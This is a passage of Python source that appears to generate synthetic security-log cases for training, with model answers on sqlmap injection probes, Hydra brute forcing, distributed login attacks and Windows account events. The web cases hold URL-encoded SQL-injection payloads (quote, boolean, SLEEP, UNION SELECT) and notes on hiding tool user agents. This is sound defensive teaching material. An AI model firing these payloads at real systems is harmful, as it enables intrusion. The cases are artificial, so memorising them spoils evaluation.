        (f"{v}", 200, base, "baseline"),
        (f"{v}%27", 500 if quote_500 else 200, 173 if quote_500 else base, "quote"),
        (f"{v}%20AND%20{n1}%3D{n1}", 200, base, "true"),
        (f"{v}%20AND%20{n1}%3D{n2}", 200, rng.randint(400, 900) if bool_diff else base, "false"),
        (f"{v}%20AND%20SLEEP%285%29", 200, base, "sleep"),
        (f"{v}%20UNION%20ALL%20SELECT%20NULL%2CNULL%2CNULL--%20-", 200 if bool_diff else 500,
         base if bool_diff else 173, "union"),
    ]
    t = _start(rng)
    lines, times = [], []
    for q, st, size, _ in probes:
        t += dt.timedelta(seconds=rng.randint(1, 3))
        times.append(t)
        lines.append(R.nginx(t, ip, f"GET {path}?{param}={q} HTTP/1.1", st, size, ua))
    signals = []
    differs = {kind: (st, size) != (200, base) for _q, st, size, kind in probes}
    by_kind = {kind: (st, size) for _q, st, size, kind in probes}
    if differs["quote"]:
        signals.append(f"the single quote (`{param}={v}%27`) returned "
                       f"{by_kind['quote'][0]} while the baseline returned 200 — the input "
                       f"probably breaks a SQL statement, a strong sign the parameter is "
                       f"injectable")
    if differs["false"] and not differs["true"]:
        signals.append(f"`AND {n1}={n1}` returned the baseline {base} bytes and "
                       f"`AND {n1}={n2}` returned {by_kind['false'][1]}: the page changes "
                       f"with an injected condition, so boolean-based injection very likely "
                       f"works")
    if differs["union"]:
        signals.append(f"the UNION probe returned {by_kind['union'][0]} — the query broke "
                       f"or was rejected, which by itself proves little (a wrong column "
                       f"count or a filter does the same)")
    # the time-delay and true-condition probes always match the baseline in these logs
    assert not differs["sleep"] and not differs["true"]
    if not signals:
        sig = ("every probe got the baseline status and size — nothing in this log shows the "
               "parameter is injectable.")
    else:
        sig = "; ".join(signals) + "."
    a = (f"**Tool:** the User-Agent `{ua}` is sqlmap's default, so this is an automated "
         f"SQL-injection test from {ip}: {len(lines)} requests to `{path}` between "
         f"{_hms(times[0])} and {_hms(times[-1])}, all varying `{param}` (a quote, "
         f"true/false conditions, a time delay, a UNION probe).\n\n"
         f"**Signals:** {sig}\n\n"
         f"**What the log does not show:** "
         + _choose(rng, [
             f"response times — the combined format has no request duration, so the "
             f"`SLEEP(5)` probe can't be judged here — or whether data left the database. "
             f"The agent string is only there because the operator didn't change it "
             f"(`--random-agent` or `--user-agent` would), so look at {ip}'s other requests "
             f"too.",
             f"whether the `SLEEP(5)` probe delayed the response: the combined format "
             f"records no request duration. Nor does it show any data leaving. And sqlmap "
             f"is only this easy to spot because its default agent was left in place — "
             f"`--random-agent` or `--user-agent` hide it — so review everything else from "
             f"{ip}.",
         ]) + "\n\n"
         f"**ATT&CK:** {_tech(X, 'T1595.002')}; {_tech(X, 'T1190')} if the injection "
         f"is confirmed.\n\n"
         f"**Next steps:** check the application and database logs at these times; fix the "
         f"query behind `{param}` with parameterized statements; block {ip}.")
    task = _choose(rng, ["What is generating these requests, and is the parameter vulnerable?",
                         "Analyze this access-log excerpt.",
                         "Identify the activity and judge how far it got."])
    return LogCase(f"v3-log-web-sqlmap-{i:02d}", "web-sqlmap", "nginx",
                   "nginx access log (combined format).", lines, task, a,
                   {"ip": ip, "param": param, "requests": len(lines),
                    "differs": sorted(k for k, d in differs.items() if d)},
                   ["T1595.002", "T1190"], difficulty="advanced")


def web_hydra(i: int, rng: random.Random, R: Render, P: Pools, X: AttackIndex) -> LogCase:
    ip, ua = P.ext(), R.L["user_agents"]["hydra_http_form"]
    path = ["/login", "/account/signin", "/portal/auth", "/admin/login"][(i // 2) % 4]
    size = rng.randint(3100, 5200)
    n = rng.randint(8, 13)
    success = i % 2 == 0
    t = _start(rng)
    lines: list[str] = []
    t0 = t
    for k in range(n):
        t += dt.timedelta(milliseconds=rng.randint(200, 1400))
        if k == 0:
            t0 = t  # measure from the first request shown, not from before it
        lines.append(R.nginx(t, ip, f"POST {path} HTTP/1.1", 200, size, ua))
    if success:
        t += dt.timedelta(milliseconds=rng.randint(200, 1400))
        lines.append(R.nginx(t, ip, f"POST {path} HTTP/1.1", 302, 0, ua))
    secs = max(1, int((t - t0).total_seconds()))
    if success:
        out = (f"the last request, at {_hms(t)}, got 302 where every earlier attempt got the "
               f"same 200 ({size} bytes, the login page again). A response unlike every "
               f"failed attempt's usually means the login succeeded: assume one guess "
               f"worked until the application log says otherwise.")
    else:
        out = (f"all {n} attempts got the same 200 response of {size} bytes — the login page "
               f"again — so none appears to have succeeded.")
    tool = _choose(rng, [
        f"`{ua}` is the default User-Agent of THC Hydra's http-post-form module, and {ip} "
        f"sent {len(lines)} login POSTs to `{path}` in about {secs} seconds — automated "
        f"password guessing. (Hydra can send a different agent with an `H=` header option, "
        f"so an ordinary agent wouldn't rule it out.)",
        f"{len(lines)} POSTs to `{path}` from {ip} in roughly {secs} seconds, all with "
        f"`{ua}` — the agent THC Hydra's http-post-form module sends unless told otherwise "
        f"(its `H=` option replaces it). This is scripted login guessing.",
    ])
    hidden = _choose(rng, [
        "the usernames and passwords tried — the access log doesn't record POST bodies. "
        "Take them from the application's authentication log",
        "what was submitted: request bodies aren't in the combined format. The "
        "application's own login log has the usernames",
    ])
    a = (f"**Tool:** {tool}\n\n"
         f"**Outcome:** {out}\n\n"
         f"**What the log does not show:** {hidden}"
         + (". Use it to identify the account that logged in at that second." if success
            else ".")
         + f"\n\n**ATT&CK:** {_tech(X, 'T1110')}; the sub-technique depends on the usernames, "
         f"which this log doesn't show.\n\n"
         f"**Next steps:** block {ip}; "
         + ("reset the compromised account's password and revoke its sessions; " if success
            else "")
         + "rate-limit failed logins per account and per source; add MFA.")
    task = _choose(rng, ["What is this traffic, and did it succeed?",
                         "Analyze these login requests.",
                         "Characterize this activity from the access log."])
    return LogCase(f"v3-log-web-hydra-{i:02d}", "web-hydra", "nginx",
                   "nginx access log (combined format).", lines, task, a,
                   {"ip": ip, "requests": len(lines), "success": success}, ["T1110"])


_BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) "
    "Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, "
    "like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0",
]


def web_distributed_login(i: int, rng: random.Random, R: Render, P: Pools,
                          X: AttackIndex) -> LogCase:
    path = ["/api/session", "/auth/login", "/v2/token", "/api/auth"][i % 4]
    ips = [P.ext() for _ in range(rng.randint(8, 12))]
    n_ok = (1, 2, 0)[i % 3]
    winners = set(rng.sample(ips, n_ok))
    t = _start(rng)
    lines, oks, stamps = [], [], []
    for ip in ips:
        t += dt.timedelta(seconds=rng.randint(5, 50))
        stamps.append(t)
        ok = ip in winners
        lines.append(R.nginx(t, ip, f"POST {path} HTTP/1.1", 200 if ok else 401,
                             rng.randint(610, 690) if ok else 54, rng.choice(_BROWSER_UAS)))
        if ok:
            oks.append((t, ip))
    if oks:
        succ = ("; ".join(f"{_hms(ts)} from {ip}" for ts, ip in oks)
                + f" — {_plural(len(oks), 'login')} with valid credentials.")
    else:
        succ = f"none — all {len(lines)} attempts got 401."
    t0 = stamps[0]
    fails = len(lines) - len(oks)
    pattern = _choose(rng, [
        f"{len(lines)} login attempts to `{path}` from {len(ips)} different addresses in "
        f"{_dur(t0, t)}, one each, with ordinary browser User-Agents; {fails} failed. That "
        f"fits a distributed login attack spread across addresses — and also {len(ips)} "
        f"separate people mistyping. This log alone can't tell them apart.",
        f"one POST to `{path}` from each of {len(ips)} addresses over {_dur(t0, t)}, every "
        f"one with a common browser agent, {fails} of them refused. A distributed, automated "
        f"login run spread out to avoid per-address limits would look like this, but so "
        f"would ordinary users; treat it as a lead, not a finding.",
        f"{len(ips)} addresses, one login attempt each, against `{path}` within "
        f"{_dur(t0, t)}; {fails} got 401. Rotating sources with browser-like agents is how "
        f"automated login attacks blend in — which is exactly why this alone doesn't prove "
        f"one.",
    ])
    unknown = _choose(rng, [
        "the usernames. With them you could tell credential stuffing (each account tried "
        "with its own leaked password) from password spraying (a few common passwords across "
        "many accounts); pull the API's authentication log for these timestamps.",
        "which accounts were tried — the access log has no usernames. The API's own "
        "authentication log for these timestamps decides between credential stuffing "
        "(leaked username/password pairs) and password spraying (common passwords across "
        "many accounts).",
        "who was targeted. Stuffing (breached credential pairs, one try per account) and "
        "spraying (a handful of passwords across many accounts) look identical here; the "
        "application's authentication log, which records usernames, separates them.",
    ])
    a = (f"**Pattern:** {pattern} First attempt {_hms(stamps[0])}, last "
         f"{_hms(stamps[-1])}.\n\n"
         f"**Successes (200):** {succ}\n\n"
         f"**What the log does not show:** {unknown} Compare the failure rate with this "
         f"endpoint's normal rate at this hour, too.\n\n"
         f"**ATT&CK:** if the usernames confirm an attack, {_tech(X, 'T1110')} — "
         f"{_tech(X, 'T1110.004')} or {_tech(X, 'T1110.003')}, depending on what they "
         f"show.\n\n"
         f"**Next steps:** "
         + ("for each account behind a 200, confirm with its owner that they logged in "
            "then; if not, or if the usernames show an attack, revoke its sessions and "
            "tokens, reset the password, and check for changes (email, MFA devices). "
            "Either way, " if oks else "")
         + "rate-limit by account as well as by address, and require MFA.")
    task = _choose(rng, ["What does this login traffic show?",
                         "Assess these authentication requests and any successes.",
                         "Is this an attack? What can and can't you conclude?"])
    return LogCase(f"v3-log-web-login-{i:02d}", "web-distributed-login", "nginx",
                   "nginx access log (combined format). The API returns 401 for bad "
                   "credentials and 200 with a session token on success.", lines, task, a,
                   {"attempts": len(lines), "sources": len(ips), "ok_ips": [ip for _, ip in oks]},
                   ["T1110"])


# ----------------------------------------------------------------------------------
# Windows
# ----------------------------------------------------------------------------------

def win_logon_failure(i: int, rng: random.Random, R: Render, P: Pools,
                      X: AttackIndex) -> LogCase:
    user, ws = PEOPLE[(i * 7 + 5) % len(PEOPLE)], WIN_WS[i % len(WIN_WS)]
    variant = ("wrong-password", "no-such-user", "locked-out", "disabled", "other-host")[i % 5]
    t = _start(rng, (7, 9))
    lines = []
    lt_int, lt_net = R.logon_type("Interactive"), R.logon_type("Network")
    failure, wrong = R.status("STATUS_LOGON_FAILURE"), R.status("STATUS_WRONG_PASSWORD")
    if variant == "other-host":
        srv, other = rng.choice(WIN_SRV), rng.choice([w for w in WIN_WS if w != ws])
        ip = P.internal()
        stamps = []
        for _ in range(rng.randint(3, 4)):
            t += dt.timedelta(minutes=rng.randint(9, 16), seconds=rng.randint(0, 59))
            stamps.append(t)
            lines.append(R.win(t, srv, "4625", TargetUserName=user, WorkstationName=other,
                               IpAddress=ip, LogonType=str(lt_net), Status=failure,
                               SubStatus=wrong))
        a = (f"**Reading:** each event is `{R.title('4625')}` on {srv} for `{user}`, with "
             f"`SubStatus={wrong}` (STATUS_WRONG_PASSWORD: the account exists, the password "
             f"was wrong) and `LogonType={lt_net}` (a network logon). They come from "
             f"{other} ({ip}), not from {user}'s workstation {ws}, at regular intervals "
             f"({_gaps(stamps)}).\n\n**Likely explanation:** something on {other} keeps retrying an old "
             f"password — a mapped drive, scheduled task or saved credential left from before "
             f"a password change. Each failure counts toward the lockout threshold, which "
             f"would explain {user} being unable to sign in.\n\n"
             f"**But check:** if {user} has never used {other}, someone there has their "
             f"username and is guessing — investigate {other} as possible credential "
             f"misuse.\n\n**ATT&CK:** none established.\n\n"
             f"**Next steps:** ask {user} about {other}; look on {other} for stored "
             f"credentials or tasks running as {user}; clear them.")
        facts: dict[str, Any] = {"variant": variant, "source": other}
    else:
        names = {"wrong-password": user, "no-such-user": user[:2] + user[3] + user[2] + user[4:],
                 "locked-out": user, "disabled": user}
        target = names[variant]
        status, sub = {
            "wrong-password": (failure, wrong),
            "no-such-user": (failure, R.status("STATUS_NO_SUCH_USER")),
            "locked-out": (R.status("STATUS_ACCOUNT_LOCKED_OUT"), "0x0"),
            "disabled": (R.status("STATUS_ACCOUNT_RESTRICTION"), R.status("STATUS_ACCOUNT_DISABLED")),
        }[variant]
        first = t + dt.timedelta(seconds=1)
        for k in range(rng.randint(2, 4)):
            t += dt.timedelta(seconds=rng.randint(8, 70))
            if k == 0:
                first = t
            lines.append(R.win(t, ws, "4625", TargetUserName=target, WorkstationName=ws,
                               IpAddress="127.0.0.1", LogonType=str(lt_int), Status=status,
                               SubStatus=sub))
        head = (f"**Reading:** {_plural(len(lines), 'event')} `{R.title('4625')}` at {ws} "
                f"between {_hms(first)} and {_hms(t)}, `LogonType={lt_int}` (an interactive "
                f"logon at the console), ")
        if variant == "wrong-password":
            a = (head + f"`SubStatus={wrong}` — STATUS_WRONG_PASSWORD: the account `{user}` "
                 f"exists and the password typed was wrong.\n\n"
                 f"**Likely cause:** a forgotten or mistyped password (Caps Lock, a recent "
                 f"change). Nothing suggests an attack: the attempts are at {user}'s own "
                 f"workstation.\n\n**ATT&CK:** none.\n\n"
                 f"**Next steps:** verify {user}'s identity and reset the password; warn that "
                 f"more failures may trigger lockout.")
        elif variant == "no-such-user":
            a = (head + f"`SubStatus={sub}` — STATUS_NO_SUCH_USER: the name typed, "
                 f"`{target}`, doesn't exist. The account is `{user}`: this is a typo in the "
                 f"username, not a password problem.\n\n**ATT&CK:** none.\n\n"
                 f"**Next steps:** have {user} retype the username; no reset needed.")
        elif variant == "locked-out":
            a = (head + f"`Status={status}` — STATUS_ACCOUNT_LOCKED_OUT: `{user}` is locked "
                 f"out, so even the right password fails until it is unlocked or the lockout "
                 f"expires.\n\n"
                 + _choose(rng, [
                     f"**The real question** is what caused the lockout. The domain "
                     f"controller's 4740 event (`{R.title('4740')}`) records the computer "
                     f"the bad attempts came from (in its `TargetDomainName` field): check "
                     f"it before unlocking.",
                     f"**Before unlocking,** find out why it locked: these events only show "
                     f"the consequence. The DC's 4740 (`{R.title('4740')}`) names the "
                     f"computer the bad passwords came from, in `TargetDomainName`.",
                 ])
                 + "\n\n**ATT&CK:** none established.\n\n"
                 "**Next steps:** find the 4740 source; if it's a device with an old "
                 "password, fix it, then unlock.")
        else:
            a = (head + f"`Status={status}` (STATUS_ACCOUNT_RESTRICTION) with "
                 f"`SubStatus={sub}` — STATUS_ACCOUNT_DISABLED: `{user}` is disabled. A "
                 f"password reset won't help.\n\n**ATT&CK:** none.\n\n"
                 f"**Next steps:** check with IAM or HR why the account was disabled (leaver "
                 f"process, security hold) before re-enabling anything.")
        facts = {"variant": variant, "target": target}
    task = _choose(rng, [f"{user} says they can't sign in. What do these events tell you?",
                         f"Explain why {user}'s logons are failing.",
                         f"Triage {user}'s helpdesk ticket using these events."])
    return LogCase(f"v3-log-win-4625-{variant}-{i:02d}", f"win-4625-{variant}", "windows",
                   f"Ticket: {user} (workstation {ws}) cannot sign in. Security events "
                   f"exported from the SIEM:", lines, task, a, facts, [],
                   difficulty="advanced" if variant in ("disabled", "other-host") else "intermediate")


def win_lockout_source(i: int, rng: random.Random, R: Render, P: Pools,
                       X: AttackIndex) -> LogCase:
    user, dc = PEOPLE[(i * 11 + 2) % len(PEOPLE)], WIN_DC[(i // 3) % len(WIN_DC)]
    variant = ("stale-device", "proxied", "many-hosts")[i % 3]
    own = WIN_WS[(i + 3) % len(WIN_WS)]
    if variant == "stale-device":
        callers = [rng.choice([w for w in WIN_WS if w != own])] * rng.randint(3, 4)
    elif variant == "proxied":
        callers = [WIN_PROXIED[(i // 3) % len(WIN_PROXIED)]] * rng.randint(3, 4)
    else:
        callers = rng.sample([w for w in WIN_WS if w != own], 3)
    t = _start(rng, (6, 9))
    lines = []
    for c in callers:
        t += dt.timedelta(minutes=rng.randint(35, 80), seconds=rng.randint(0, 59))
        lines.append(R.win(t, dc, "4740", TargetUserName=user, TargetDomainName=c,
                           SubjectUserName=f"{dc}$"))
    distinct = sorted(set(callers))
    a = (f"**Reading:** {_plural(len(lines), 'lockout')} of `{user}` (event 4740, "
         f"`{R.title('4740')}`). In 4740 the computer the failed attempts came from is "
         f"in `TargetDomainName` — despite the name — and `SubjectUserName` is the account "
         f"that performed the lockout ({dc}$, the domain controller).\n\n")
    if variant == "stale-device":
        a += (f"**Source:** always `{callers[0]}`, which isn't {user}'s workstation ({own}). "
              f"The most common cause is an old password saved on that machine (mapped drive, "
              f"service, scheduled task) retrying after a change.\n\n"
              f"**ATT&CK:** none established from these events.\n\n"
              f"**Next steps:** find what on {callers[0]} uses {user}'s credentials and "
              f"update or remove it; if {user} has no reason to use {callers[0]}, treat it "
              f"as credential misuse and investigate that machine.")
    elif variant == "proxied":
        a += (f"**Source:** always `{callers[0]}`. If, as its name suggests, it is a mail "
              f"server that authenticates on behalf of clients (webmail, phone sync), the "
              f"failed passwords most likely arrived through it — a relay, not the origin.\n\n"
              f"**ATT&CK:** none established from these events.\n\n"
              f"**Next steps:** read {callers[0]}'s own logs for the client addresses behind "
              f"these failures. One client address usually means "
              f"{RELAY_TYPICAL[callers[0]]}; many outside addresses would mean someone is "
              f"guessing {user}'s password through it.")
    else:
        a += (f"**Source:** {len(distinct)} different computers ({', '.join(distinct)}), none "
              f"of them {user}'s workstation {own}. Several sources for one account is less "
              f"likely a single stale device: either the password is saved on several "
              f"machines, or someone is trying it from several hosts.\n\n"
              f"**ATT&CK:** none established from these events.\n\n"
              f"**Next steps:** check each machine for stored {user} credentials and for who "
              f"was logged on when the lockouts occurred; reset the password only after the "
              f"sources are explained.")
    task = _choose(rng, [f"Where are {user}'s lockouts coming from?",
                         f"{user} keeps getting locked out. What do these events show?",
                         "Find the source of these lockouts and say what to do next."])
    return LogCase(f"v3-log-win-4740-{variant}-{i:02d}", f"win-4740-{variant}", "windows",
                   f"Domain controller {dc}. {user}'s own workstation is {own}.", lines, task, a,
                   {"user": user, "callers": distinct}, [], difficulty="advanced")


def win_new_local_admin(i: int, rng: random.Random, R: Render, P: Pools,
                        X: AttackIndex) -> LogCase:
    srv = WIN_SRV[i % len(WIN_SRV)]
    variant = ("approved", "unexpected", "two-accounts")[i % 3]
    machine = (rng.randint(10**9, 4 * 10**9), rng.randint(10**9, 4 * 10**9),
               rng.randint(10**8, 4 * 10**9))
    creator = (f"adm_{PEOPLE[(i * 3) % len(PEOPLE)]}" if variant == "approved"
               else rng.choice(["svc_reports", "svc_scanner", "svc_printmon"]))
    purposes = {"bkagent": "the backup agent", "svc_patch": "patch deployment",
                "monitor01": "the monitoring agent", "updsvc": "the update service",
                "support_tmp": "a vendor support visit", "helpdesk2": "second-line support"}
    names = rng.sample(sorted(purposes), 2)
    rid = rng.randint(1003, 1019)
    new, sid = names[0], _sid(rng, rid, machine)
    t = _start(rng, (13, 16) if variant == "approved" else (1, 4))
    t_create = t
    lines = [R.win(t, srv, "4720", SubjectUserName=creator, TargetUserName=new, TargetSid=sid)]
    other_sid = None
    if variant == "two-accounts":
        t += dt.timedelta(seconds=rng.randint(20, 90))
        other_sid = _sid(rng, rid + 1, machine)
        lines.append(R.win(t, srv, "4720", SubjectUserName=creator, TargetUserName=names[1],
                           TargetSid=other_sid))
    t_add = t + dt.timedelta(seconds=rng.randint(10, 60))
    lines.append(R.win(t_add, srv, "4732", SubjectUserName=creator, MemberName="-",
                       MemberSid=sid, TargetUserName="Administrators"))
    core = (f"**What happened:** `{creator}` created local account `{new}` "
            f"(4720, `{R.title('4720')}`; SID `{sid}`) and then added a member to the "
            f"local `Administrators` group (4732). The 4732 `MemberName` is `-`, which is "
            f"normal for local groups, so match on `MemberSid`: it is `{sid}`, the SID of "
            f"`{new}`.")
    if variant == "two-accounts":
        core += (f" The second new account, `{names[1]}` (`{other_sid}`), was not added to "
                 f"the group.")
    if variant == "approved":
        a = (core + f"\n\n**Assessment:** this matches the approved change: the right "
             f"account, made by an administrator account, during working hours.\n\n"
             f"**ATT&CK:** none, once confirmed against the change record.\n\n"
             f"**Next steps:** confirm `{new}` needs local admin rather than a narrower "
             f"group, and that its password is managed.")
        tech: list[str] = []
        ctx = (f"Member server {srv}. Change CHG-{rng.randint(4000, 9999)} (approved): create "
               f"local account `{new}` for {purposes[new]} and add it to Administrators.")
    else:
        a = (core + f"\n\n**Assessment:** a service account (`{creator}`) creating a local "
             f"administrator at {t:%H:%M}, with no change scheduled, looks like a persistence "
             f"step — a privileged local account that survives domain password resets — until "
             f"a change record or the account's owner explains it. `{creator}` is probably "
             f"compromised.\n\n"
             f"**ATT&CK:** {_tech(X, 'T1136.001', 'T1098.007')}.\n\n"
             f"**Next steps:** disable `{new}`"
             + (f" and `{names[1]}` (keep them" if variant == "two-accounts"
                else " (keep it")
             + f" for evidence); find where `{creator}` logged on from before "
               f"{_hms(t_create)}; rotate `{creator}`'s "
               f"credentials and review {srv} for other changes.")
        tech = ["T1136.001", "T1098.007"]
        ctx = f"Member server {srv}. No changes are scheduled on it this week."
    task = _choose(rng, ["Explain these events and say whether they are a concern.",
                         "Which account ended up with administrator rights, and is that "
                         "expected?",
                         "Assess this account activity."])
    return LogCase(f"v3-log-win-localadmin-{variant}-{i:02d}", f"win-localadmin-{variant}",
                   "windows", ctx, lines, task, a,
                   {"creator": creator, "admin_account": new, "sid": sid}, tech,
                   difficulty="advanced")


def win_explicit_creds(i: int, rng: random.Random, R: Render, P: Pools,
                       X: AttackIndex) -> LogCase:
    ws = WIN_WS[(i + 5) % len(WIN_WS)]
    variant = ("own-admin", "other-admin")[i % 2]
    user = PEOPLE[(i * 13 + 4) % len(PEOPLE)]
    t = _start(rng, (9, 17))
    lines = []
    if variant == "own-admin":
        # runas starts the program on this machine: TargetServerName is "localhost"
        # (Microsoft's 4648 field reference, in the log-format ledger).
        target, srv = f"{user}_adm", "localhost"
        proc = r"C:\Windows\System32\runas.exe"
        t += dt.timedelta(seconds=5)
        lines.append(R.win(t, ws, "4648", SubjectUserName=user, TargetUserName=target,
                           TargetServerName=srv, ProcessName=proc))
        a = (f"**Reading:** `{R.title('4648')}` on {ws}. `SubjectUserName` (`{user}`) is the "
             f"account that asked for the logon; `TargetUserName` (`{target}`) is the account "
             f"whose credentials were supplied; `TargetServerName` is `{srv}`, so the program "
             f"was to run on this workstation. `{user}` used `runas.exe` to start a program as "
             f"their own admin account. 4648 records the attempt, not its outcome — the "
             f"matching 4624 or 4625 on {ws} shows whether the logon succeeded.\n\n"
             f"**Assessment:** expected — the separate-admin-account practice working as "
             f"intended, provided `{target}` belongs to {user}.\n\n**ATT&CK:** none.\n\n"
             f"**Next steps:** none.")
        facts: dict[str, Any] = {"subject": user, "target": target, "servers": [srv]}
        tech: list[str] = []
    else:
        owner = PEOPLE[(i * 13 + 9) % len(PEOPLE)]
        target = f"{owner}_adm"
        proc = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        servers = rng.sample(WIN_SRV, rng.randint(3, 5))
        t0 = t
        for k, s in enumerate(servers):
            t += dt.timedelta(seconds=rng.randint(4, 25))
            if k == 0:
                t0 = t  # measure from the first event shown
            lines.append(R.win(t, ws, "4648", SubjectUserName=user, TargetUserName=target,
                               TargetServerName=s, ProcessName=proc))
        a = (f"**Reading:** {_plural(len(lines), 'event')} `{R.title('4648')}` on {ws}. "
             f"`SubjectUserName` is the account that asked for the logons (`{user}`); "
             f"`TargetUserName` is the account whose credentials were supplied "
             f"(`{target}`, {owner}'s admin account); `TargetServerName` lists where: "
             f"{', '.join(servers)} — {len(servers)} servers in "
             f"{int((t - t0).total_seconds())} seconds, from `powershell.exe`.\n\n"
             f"**Assessment:** {user}'s session supplied another person's administrator "
             f"credentials to several servers in quick succession. 4648 records the attempts, "
             f"not whether the servers accepted them — but someone using credentials that "
             f"aren't theirs is a likely sign of credential theft and attempted lateral "
             f"movement until proven otherwise.\n\n"
             f"**ATT&CK:** {_tech(X, 'T1078.002')} for {_tech(X, 'TA0008')} — attempted; "
             f"confirmed only where a server accepted the logon.\n\n"
             f"**Next steps:** check each listed server for logons by `{target}` at these "
             f"times — 4624 (accepted) or 4625 (refused) — and what ran afterwards, and ask "
             f"{owner} whether they recognise this. If any logon succeeded or {owner} doesn't, "
             f"reset `{target}`, revoke its sessions and isolate {ws}. Either way, find how "
             f"{user}'s session came to use the credentials.")
        facts = {"subject": user, "target": target, "servers": servers}
        tech = ["T1078.002"]
    task = _choose(rng, ["Whose credentials were used, by whom, and where? Is it a concern?",
                         "Interpret these explicit-credential events.",
                         "Assess this activity on the workstation."])
    return LogCase(f"v3-log-win-4648-{variant}-{i:02d}", f"win-4648-{variant}", "windows",
                   f"Security log of workstation {ws}.", lines, task, a, facts, tech,
                   difficulty="advanced")


#: (generator, number of cases)
SCENARIOS: list[tuple[Callable[..., LogCase], int]] = [
    (ssh_distributed, 10),
    (ssh_success_context, 12),
    (ssh_publickey, 9),
    (sudo_denied, 10),
    (sudo_session, 12),
    (web_sqlmap, 10),
    (web_hydra, 8),
    (web_distributed_login, 9),
    (win_logon_failure, 12),
    (win_lockout_source, 9),
    (win_new_local_admin, 9),
    (win_explicit_creds, 6),
]


def generate(ledger: dict[str, Any], index: AttackIndex) -> list[LogCase]:
    R = Render(ledger)
    banned = set(re.findall(r"\b\d{1,3}(?:\.\d{1,3}){3}\b", benchmark_text()))
    cases = []
    for gen, n in SCENARIOS:
        for i in range(n):
            rng = random.Random(f"sft_v0.3-log-{gen.__name__}-{i}")
            cases.append(gen(i, rng, R, Pools(rng, banned), index))
    return cases
